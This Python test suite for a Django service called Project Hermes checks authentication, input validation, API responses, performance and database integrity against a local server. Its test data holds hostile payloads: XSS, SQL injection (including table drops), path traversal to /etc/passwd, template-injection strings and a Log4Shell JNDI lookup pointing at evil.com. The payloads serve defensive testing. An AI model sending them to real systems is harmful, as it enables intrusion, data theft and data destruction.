#!/usr/bin/env python3
"""
Project Hermes - Comprehensive Security & QA Test Suite
======================================================

This script performs comprehensive security and QA testing on Project Hermes:
1. Security Testing (Authentication, Authorization, Input Validation)
2. API Endpoint Testing (All endpoints, data validation, error handling)
3. Integration Testing (Hermes-Pioneer flow)
4. Performance Testing (Load, response times)
5. Data Integrity Testing (Database operations, data validation)
6. Error Handling Testing (Edge cases, malformed requests)

Run with: python security_qa_test_suite.py
"""

import os
import sys
import django
import json
import requests
import time
import hashlib
import hmac
from datetime import datetime, timedelta
from urllib.parse import urljoin
import concurrent.futures
import threading

# Setup Django
os.environ.setdefault('DJANGO_SETTINGS_MODULE', 'hermes_service.settings')
django.setup()

from integrations.models import Connector, Finding, IntegrationProvider
from integrations.pioneer_client import PIONEERClient

class HermesSecurityQATester:
    def __init__(self, base_url="http://localhost:8001"):
        self.base_url = base_url
        self.test_results = {
            'security': {'passed': 0, 'failed': 0, 'tests': []},
            'api': {'passed': 0, 'failed': 0, 'tests': []},
            'integration': {'passed': 0, 'failed': 0, 'tests': []},
            'performance': {'passed': 0, 'failed': 0, 'tests': []},
            'data_integrity': {'passed': 0, 'failed': 0, 'tests': []},
            'error_handling': {'passed': 0, 'failed': 0, 'tests': []}
        }
        self.session = requests.Session()
        self.test_data = self._create_test_data()
    
    def _create_test_data(self):
        """Create test data for testing"""
        return {
            'malicious_payloads': [
                "<script>alert('xss')</script>",
                "'; DROP TABLE users; --",
                "../../../etc/passwd",
                "${jndi:ldap://evil.com/a}",
                "{{7*7}}",
                "{{config.items()}}",
                "{{''.__class__.__mro__[2].__subclasses__()}}"
            ],
            'invalid_uuids': [
                "not-a-uuid",
                "123",
                "00000000-0000-0000-0000-00000000000g",
                "00000000-0000-0000-0000-00000000000000000"
            ],
            'large_payloads': [
                "A" * 10000,  # 10KB string
                "A" * 100000, # 100KB string
                "A" * 1000000 # 1MB string
            ]
        }
    
    def _log_test(self, category, test_name, passed, details=""):
        """Log test result"""
        result = {
            'test': test_name,
            'passed': passed,
            'details': details,
            'timestamp': datetime.now().isoformat()
        }
        self.test_results[category]['tests'].append(result)
        if passed:
            self.test_results[category]['passed'] += 1
            print(f"  ✅ {test_name}")
        else:
            self.test_results[category]['failed'] += 1
            print(f"  ❌ {test_name}: {details}")
    
    def _make_request(self, method, endpoint, **kwargs):
        """Make HTTP request with error handling"""
        try:
            url = urljoin(self.base_url, endpoint)
            response = self.session.request(method, url, timeout=10, **kwargs)
            return response
        except requests.exceptions.RequestException as e:
            return None
    
    def test_security_authentication(self):
        """Test authentication security"""
        print("\n🔐 Testing Authentication Security...")
        
        # Test 1: Unauthenticated access to protected endpoints
        protected_endpoints = [
            '/api/v1/integrations/connectors/',
            '/api/v1/integrations/findings/',
            '/api/v1/integrations/connectors/123/validate/',
            '/api/v1/integrations/connectors/123/sync/'
        ]
        
        for endpoint in protected_endpoints:
            response = self._make_request('GET', endpoint)
            if response and response.status_code == 403:
                self._log_test('security', f'Unauthenticated access blocked: {endpoint}', True)
            else:
                self._log_test('security', f'Unauthenticated access blocked: {endpoint}', False, 
                             f"Status: {response.status_code if response else 'No response'}")
        
        # Test 2: Invalid JWT tokens
        invalid_tokens = [
            'invalid-token',
            'Bearer invalid-token',
            'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.invalid',
            'Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.invalid'
        ]
        
        for token in invalid_tokens:
            headers = {'Authorization': token}
            response = self._make_request('GET', '/api/v1/integrations/connectors/', headers=headers)
            if response and response.status_code == 403:
                self._log_test('security', f'Invalid JWT rejected: {token[:20]}...', True)
            else:
                self._log_test('security', f'Invalid JWT rejected: {token[:20]}...', False,
                             f"Status: {response.status_code if response else 'No response'}")
        
        # Test 3: SQL Injection attempts
        sql_payloads = [
            "'; DROP TABLE connectors; --",
            "' OR '1'='1",
            "'; INSERT INTO connectors VALUES ('hacked'); --",
            "' UNION SELECT * FROM connectors --"
        ]
        
        for payload in sql_payloads:
            response = self._make_request('GET', f'/api/v1/integrations/connectors/?search={payload}')
            if response and response.status_code in [400, 403, 404]:
                self._log_test('security', f'SQL injection blocked: {payload[:30]}...', True)
            else:
                self._log_test('security', f'SQL injection blocked: {payload[:30]}...', False,
                             f"Status: {response.status_code if response else 'No response'}")
    
    def test_security_input_validation(self):
        """Test input validation security"""
        print("\n🛡️ Testing Input Validation Security...")
        
        # Test 1: XSS payloads
        for payload in self.test_data['malicious_payloads']:
            response = self._make_request('POST', '/api/v1/integrations/connectors/', 
                                        json={'name': payload, 'provider_id': 'test'})
            if response and response.status_code in [400, 403, 422]:
                self._log_test('security', f'XSS payload blocked: {payload[:30]}...', True)
            else:
                self._log_test('security', f'XSS payload blocked: {payload[:30]}...', False,
                             f"Status: {response.status_code if response else 'No response'}")
        
        # Test 2: Invalid UUIDs
        for invalid_uuid in self.test_data['invalid_uuids']:
            response = self._make_request('GET', f'/api/v1/integrations/connectors/{invalid_uuid}/')
            if response and response.status_code in [400, 404]:
                self._log_test('security', f'Invalid UUID rejected: {invalid_uuid}', True)
            else:
                self._log_test('security', f'Invalid UUID rejected: {invalid_uuid}', False,
                             f"Status: {response.status_code if response else 'No response'}")
        
        # Test 3: Large payloads
        for payload in self.test_data['large_payloads']:
            response = self._make_request('POST', '/api/v1/integrations/connectors/',
                                        json={'name': payload, 'provider_id': 'test'})
            if response and response.status_code in [400, 413, 422]:
                self._log_test('security', f'Large payload rejected: {len(payload)} chars', True)
            else:
                self._log_test('security', f'Large payload rejected: {len(payload)} chars', False,
                             f"Status: {response.status_code if response else 'No response'}")
    
    def test_api_endpoints(self):
        """Test all API endpoints"""
        print("\n🌐 Testing API Endpoints...")
        
        # Test 1: Health endpoints
        health_endpoints = [
            '/api/v1/integrations/healthz',
            '/api/v1/integrations/readyz'
        ]
        
        for endpoint in health_endpoints:
            response = self._make_request('GET', endpoint)
            if response and response.status_code == 200:
                self._log_test('api', f'Health endpoint accessible: {endpoint}', True)
            else:
                self._log_test('api', f'Health endpoint accessible: {endpoint}', False,
                             f"Status: {response.status_code if response else 'No response'}")
        
        # Test 2: Integration providers endpoint
        response = self._make_request('GET', '/api/v1/integrations/integration-providers/')
        if response and response.status_code == 200:
            try:
                data = response.json()
                if isinstance(data, list) and len(data) > 0:
                    self._log_test('api', 'Integration providers endpoint returns data', True,
                                 f"Found {len(data)} providers")
                else:
                    self._log_test('api', 'Integration providers endpoint returns data', False,
                                 "Empty or invalid response")
            except json.JSONDecodeError:
                self._log_test('api', 'Integration providers endpoint returns data', False,
                             "Invalid JSON response")
        else:
            self._log_test('api', 'Integration providers endpoint returns data', False,
                         f"Status: {response.status_code if response else 'No response'}")
        
        # Test 3: Protected endpoints require authentication
        protected_endpoints = [
            ('GET', '/api/v1/integrations/connectors/'),
            ('POST', '/api/v1/integrations/connectors/'),
            ('GET', '/api/v1/integrations/findings/'),
            ('GET', '/api/v1/integrations/')
        ]
        
        for method, endpoint in protected_endpoints:
            response = self._make_request(method, endpoint)
            if response and response.status_code == 403:
                self._log_test('api', f'Protected endpoint requires auth: {method} {endpoint}', True)
            else:
                self._log_test('api', f'Protected endpoint requires auth: {method} {endpoint}', False,
                             f"Status: {response.status_code if response else 'No response'}")
    
    def test_data_validation(self):
        """Test data validation"""
        print("\n📊 Testing Data Validation...")
        
        # Test 1: Invalid JSON
        response = self._make_request('POST', '/api/v1/integrations/connectors/',
                                    data='{"invalid": json}', 
                                    headers={'Content-Type': 'application/json'})
        if response and response.status_code in [400, 422]:
            self._log_test('data_integrity', 'Invalid JSON rejected', True)
        else:
            self._log_test('data_integrity', 'Invalid JSON rejected', False,
                         f"Status: {response.status_code if response else 'No response'}")
        
        # Test 2: Missing required fields
        response = self._make_request('POST', '/api/v1/integrations/connectors/',
                                    json={})
        if response and response.status_code in [400, 422]:
            self._log_test('data_integrity', 'Missing required fields rejected', True)
        else:
            self._log_test('data_integrity', 'Missing required fields rejected', False,
                         f"Status: {response.status_code if response else 'No response'}")
        
        # Test 3: Invalid field types
        response = self._make_request('POST', '/api/v1/integrations/connectors/',
                                    json={'name': 123, 'provider_id': True})
        if response and response.status_code in [400, 422]:
            self._log_test('data_integrity', 'Invalid field types rejected', True)
        else:
            self._log_test('data_integrity', 'Invalid field types rejected', False,
                         f"Status: {response.status_code if response else 'No response'}")
    
    def test_performance(self):
        """Test performance and load"""
        print("\n⚡ Testing Performance...")
        
        # Test 1: Response time for health endpoint
        start_time = time.time()
        response = self._make_request('GET', '/api/v1/integrations/healthz')
        end_time = time.time()
        
        response_time = (end_time - start_time) * 1000  # Convert to milliseconds
        
        if response and response.status_code == 200 and response_time < 1000:
            self._log_test('performance', 'Health endpoint response time', True,
                         f"{response_time:.2f}ms")
        else:
            self._log_test('performance', 'Health endpoint response time', False,
                         f"{response_time:.2f}ms, Status: {response.status_code if response else 'No response'}")
        
        # Test 2: Concurrent requests
        def make_concurrent_request():
            return self._make_request('GET', '/api/v1/integrations/healthz')
        
        start_time = time.time()
        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
            futures = [executor.submit(make_concurrent_request) for _ in range(10)]
            results = [future.result() for future in concurrent.futures.as_completed(futures)]
        end_time = time.time()
        
        successful_requests = sum(1 for r in results if r and r.status_code == 200)
        total_time = (end_time - start_time) * 1000
        
        if successful_requests >= 8:  # Allow 2 failures
            self._log_test('performance', 'Concurrent request handling', True,
                         f"{successful_requests}/10 successful in {total_time:.2f}ms")
        else:
            self._log_test('performance', 'Concurrent request handling', False,
                         f"{successful_requests}/10 successful in {total_time:.2f}ms")
    
    def test_error_handling(self):
        """Test error handling"""
        print("\n🚨 Testing Error Handling...")
        
        # Test 1: Non-existent endpoints
        response = self._make_request('GET', '/api/v1/integrations/nonexistent/')
        if response and response.status_code == 404:
            self._log_test('error_handling', 'Non-existent endpoint returns 404', True)
        else:
            self._log_test('error_handling', 'Non-existent endpoint returns 404', False,
                         f"Status: {response.status_code if response else 'No response'}")
        
        # Test 2: Invalid HTTP methods
        response = self._make_request('DELETE', '/api/v1/integrations/healthz')
        if response and response.status_code in [405, 403]:
            self._log_test('error_handling', 'Invalid HTTP method rejected', True)
        else:
            self._log_test('error_handling', 'Invalid HTTP method rejected', False,
                         f"Status: {response.status_code if response else 'No response'}")
        
        # Test 3: Malformed requests
        response = self._make_request('POST', '/api/v1/integrations/connectors/',
                                    data='not json',
                                    headers={'Content-Type': 'application/json'})
        if response and response.status_code in [400, 422]:
            self._log_test('error_handling', 'Malformed request rejected', True)
        else:
            self._log_test('error_handling', 'Malformed request rejected', False,
                         f"Status: {response.status_code if response else 'No response'}")
    
    def test_integration_flow(self):
        """Test Hermes-Pioneer integration flow"""
        print("\n🔗 Testing Integration Flow...")
        
        # Test 1: Pioneer connection
        try:
            pioneer_response = requests.get('http://localhost:8030/healthz', timeout=5)
            if pioneer_response.status_code == 200:
                self._log_test('integration', 'Pioneer service accessible', True)
            else:
                self._log_test('integration', 'Pioneer service accessible', False,
                             f"Status: {pioneer_response.status_code}")
        except requests.exceptions.RequestException:
            self._log_test('integration', 'Pioneer service accessible', False, "Connection failed")
        
        # Test 2: Hermes-Pioneer data flow (mock)
        try:
            # Create test connector and finding
            provider = IntegrationProvider.objects.filter(slug='sonarqube').first()
            if provider:
                connector = Connector.objects.filter(provider=provider).first()
                if connector:
                    findings = Finding.objects.filter(connector=connector)
                    if findings.exists():
                        self._log_test('integration', 'Test data available for integration', True,
                                     f"Found {findings.count()} findings")
                    else:
                        self._log_test('integration', 'Test data available for integration', False,
                                     "No findings found")
                else:
                    self._log_test('integration', 'Test data available for integration', False,
                                 "No test connector found")
            else:
                self._log_test('integration', 'Test data available for integration', False,
                             "No SonarQube provider found")
        except Exception as e:
            self._log_test('integration', 'Test data available for integration', False, str(e))
        
        # Test 3: Pioneer client functionality
        try:
            client = PIONEERClient()
            self._log_test('integration', 'Pioneer client instantiated', True)
        except Exception as e:
            self._log_test('integration', 'Pioneer client instantiated', False, str(e))
    
    def test_database_integrity(self):
        """Test database integrity"""
        print("\n🗄️ Testing Database Integrity...")
        
        # Test 1: Provider count
        try:
            provider_count = IntegrationProvider.objects.count()
            if provider_count > 0:
                self._log_test('data_integrity', 'Integration providers in database', True,
                             f"Found {provider_count} providers")
            else:
                self._log_test('data_integrity', 'Integration providers in database', False,
                             "No providers found")
        except Exception as e:
            self._log_test('data_integrity', 'Integration providers in database', False, str(e))
        
        # Test 2: Connector count
        try:
            connector_count = Connector.objects.count()
            self._log_test('data_integrity', 'Connectors in database', True,
                         f"Found {connector_count} connectors")
        except Exception as e:
            self._log_test('data_integrity', 'Connectors in database', False, str(e))
        
        # Test 3: Finding count
        try:
            finding_count = Finding.objects.count()
            self._log_test('data_integrity', 'Findings in database', True,
                         f"Found {finding_count} findings")
        except Exception as e:
            self._log_test('data_integrity', 'Findings in database', False, str(e))
    
    def run_all_tests(self):
        """Run all test suites"""
        print("🚀 Starting Hermes Security & QA Test Suite")
        print("=" * 60)
        
        start_time = time.time()
        
        # Run all test categories
        self.test_security_authentication()
        self.test_security_input_validation()
        self.test_api_endpoints()
        self.test_data_validation()
        self.test_performance()
        self.test_error_handling()
        self.test_integration_flow()
        self.test_database_integrity()
        
        end_time = time.time()
        total_time = end_time - start_time
        
        # Generate report
        self.generate_report(total_time)
    
    def generate_report(self, total_time):
        """Generate comprehensive test report"""
        print("\n" + "=" * 60)
        print("📊 HERMES SECURITY & QA TEST REPORT")
        print("=" * 60)
        
        total_passed = 0
        total_failed = 0
        
        for category, results in self.test_results.items():
            passed = results['passed']
            failed = results['failed']
            total_passed += passed
            total_failed += failed
            
            print(f"\n{category.upper().replace('_', ' ')}:")
            print(f"  ✅ Passed: {passed}")
            print(f"  ❌ Failed: {failed}")
            print(f"  📊 Total:  {passed + failed}")
            
            if failed > 0:
                print("  Failed Tests:")
                for test in results['tests']:
                    if not test['passed']:
                        print(f"    - {test['test']}: {test['details']}")
        
        print(f"\n📈 OVERALL RESULTS:")
        print(f"  ✅ Total Passed: {total_passed}")
        print(f"  ❌ Total Failed: {total_failed}")
        print(f"  📊 Total Tests:  {total_passed + total_failed}")
        print(f"  ⏱️  Total Time:   {total_time:.2f} seconds")
        
        success_rate = (total_passed / (total_passed + total_failed)) * 100 if (total_passed + total_failed) > 0 else 0
        print(f"  🎯 Success Rate: {success_rate:.1f}%")
        
        # Security recommendations
        if self.test_results['security']['failed'] > 0:
            print(f"\n🔒 SECURITY RECOMMENDATIONS:")
            print("  - Review failed security tests")
            print("  - Implement additional input validation")
            print("  - Strengthen authentication mechanisms")
            print("  - Add rate limiting and DDoS protection")
        
        # Performance recommendations
        if self.test_results['performance']['failed'] > 0:
            print(f"\n⚡ PERFORMANCE RECOMMENDATIONS:")
            print("  - Optimize database queries")
            print("  - Implement caching strategies")
            print("  - Add connection pooling")
            print("  - Consider load balancing")
        
        print(f"\n{'✅ ALL TESTS PASSED' if total_failed == 0 else '❌ SOME TESTS FAILED'}")
        print("=" * 60)

def main():
    """Main function"""
    print("🔍 Hermes Security & QA Test Suite")
    print("Testing Project Hermes for security vulnerabilities and QA issues")
    
    tester = HermesSecurityQATester()
    tester.run_all_tests()
    
    return 0

if __name__ == '__main__':
    sys.exit(main())

